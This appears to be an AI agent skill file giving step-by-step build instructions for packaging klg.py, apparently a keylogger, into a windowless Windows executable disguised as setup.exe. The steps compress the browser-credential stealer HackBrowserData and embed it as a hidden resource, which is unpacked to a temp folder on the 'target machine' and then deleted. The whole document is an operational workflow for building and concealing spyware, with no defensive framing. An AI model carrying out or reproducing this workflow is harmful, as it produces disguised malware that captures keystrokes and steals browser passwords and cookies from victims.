---
name: build-executable
description: Automated packaging workflow for compiling klg.py into setup.exe using PyInstaller clean environment, checking syntax, moving output, and cleaning up temporary files.
---

# Build Executable Skill

This skill defines the standardized workflow for packaging `klg.py` into a lightweight, standalone Windows executable (`setup.exe`).

## Workflow Steps

1. **Syntax Verification**:
   Before compiling, always verify Python code syntax using the virtual environment Python interpreter:
   ```bash
   .\clean_env\Scripts\python.exe -m py_compile klg.py
   ```

2. **Payload packing** (RCDATA source for `/browser`):
   `hack-browser-data.exe` is xz-compressed into `hbd_payload.xz` (~3.3MB) because
   PyInstaller's `--resource` treats a PE source file as "copy resources from that PE" and
   would embed nothing; a non-PE payload is embedded as raw data.
   ```bash
   .\clean_env\Scripts\python.exe -c "import lzma,pathlib;pathlib.Path('hbd_payload.xz').write_bytes(lzma.compress(pathlib.Path(r'HackBrowserData\hack-browser-data.exe').read_bytes(),preset=6))"
   ```

3. **PyInstaller Compilation**:
   Run PyInstaller using the clean virtual environment interpreter to exclude unnecessary heavy dependencies (e.g., `numpy`, `cv2`) and keep executable size minimal (~47MB):
   ```bash
   .\clean_env\Scripts\python.exe -m PyInstaller --onefile --noconsole --clean --name setup --resource "hbd_payload.xz,10,HACKBROWSERDATA" --hidden-import pynput.keyboard._win32 --exclude-module numpy --exclude-module cv2 klg.py
   ```
   `--resource "hbd_payload.xz,10,HACKBROWSERDATA"` embeds the payload into `setup.exe` as an
   RCDATA resource (type 10) named `HACKBROWSERDATA`, so no extra `.exe` sits next to the
   tool on the target machine. `klg.py` reads that resource from its own image with
   `FindResourceW` + `lzma.decompress`, unpacks it into `%TEMP%\klg_hbd_*` for the run and
   deletes the folder afterwards. Without the flag, `/browser` reports that the binary could
   not be unpacked.

4. **Artifact Relocation & Cleanup**:
   Once PyInstaller completes, move `dist\setup.exe` to the root folder `.\setup.exe` and remove build artifacts (including the temporary payload):
   ```cmd
   if exist dist\setup.exe move /Y dist\setup.exe .\setup.exe >nul & if exist build rd /S /Q build & if exist dist rd /S /Q dist & if exist setup.spec del /F /Q setup.spec & if exist hbd_payload.xz del /F /Q hbd_payload.xz
   ```

5. **Verification**:
   Verify that `setup.exe` exists in the root `klg` directory and check its size (~50MB), and confirm the RCDATA resource is present:
   ```bash
   .\clean_env\Scripts\python.exe -c "from PyInstaller.utils.win32 import winresource; print({t: {n: {l: len(d) for l, d in v.items()} for n, v in ns.items()} for t, ns in winresource.get_resources('setup.exe').items() if t == 10})"
   ```
